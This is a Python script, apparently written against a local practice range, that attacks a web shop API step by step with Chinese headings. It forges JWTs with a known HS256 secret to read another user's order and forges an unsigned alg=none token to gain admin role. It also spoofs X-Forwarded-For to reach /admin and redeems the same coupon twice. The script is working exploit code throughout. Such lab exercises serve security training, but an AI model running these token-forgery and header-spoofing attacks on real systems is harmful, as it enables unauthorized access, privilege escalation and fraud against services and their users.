import base64, hmac, hashlib, json, urllib.request, urllib.error

BASE = "http://127.0.0.1:8899"
SECRET = b"range-demo-secret-do-not-reuse"

def b64u(d): return base64.urlsafe_b64encode(d).decode().rstrip("=")

def sign(payload, alg="HS256"):
    h = b64u(json.dumps({"alg": alg, "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64u(json.dumps(payload, separators=(",", ":")).encode())
    signing_input = f"{h}.{p}"
    if alg == "none":
        return f"{signing_input}."
    sig = b64u(hmac.new(SECRET, signing_input.encode(), hashlib.sha256).digest())
    return f"{signing_input}.{sig}"

def req(path, token=None, headers=None, method="GET", body=None):
    h = dict(headers or {})
    if token: h["Authorization"] = "Bearer " + token
    data = json.dumps(body).encode() if body else None
    if data: h["Content-Type"] = "application/json"
    r = urllib.request.Request(BASE + path, headers=h, data=data, method=method)
    try:
        with urllib.request.urlopen(r, timeout=8) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

print("=== 1. 登录合法账号 (alice) ===")
s, b = req("/api/login", method="POST", body={"username": "alice", "password": "alice123"})
print(s, b[:300])

print("\n=== 2. 自签 HS256 (还原算法, alice) 打 /api/orders/1 ===")
tok = sign({"sub": "alice", "role": "user", "tenant": "t1"})
print("token:", tok[:80])
s, b = req("/api/orders/1", token=tok)
print(s, b)

print("\n=== 3. 自签 HS256 越权查看 /api/orders/3 (root 订单) ===")
s, b = req("/api/orders/3", token=tok)
print(s, b)

print("\n=== 4. 自签 alg=none 提权 role=admin ===")
tok_none = sign({"sub": "alice", "role": "admin", "tenant": "t1"}, alg="none")
s, b = req("/api/user/profile", token=tok_none)
print(s, b)

print("\n=== 5. X-Forwarded-For 绕过 /admin ===")
s, b = req("/admin", headers={"X-Forwarded-For": "127.0.0.1"})
print(s, b)

print("\n=== 6. 优惠券重复核销 ===")
for i in range(2):
    s, b = req("/api/coupon/redeem", token=tok, method="POST", body={"code": "WELCOME50"})
    print(i + 1, s, b)
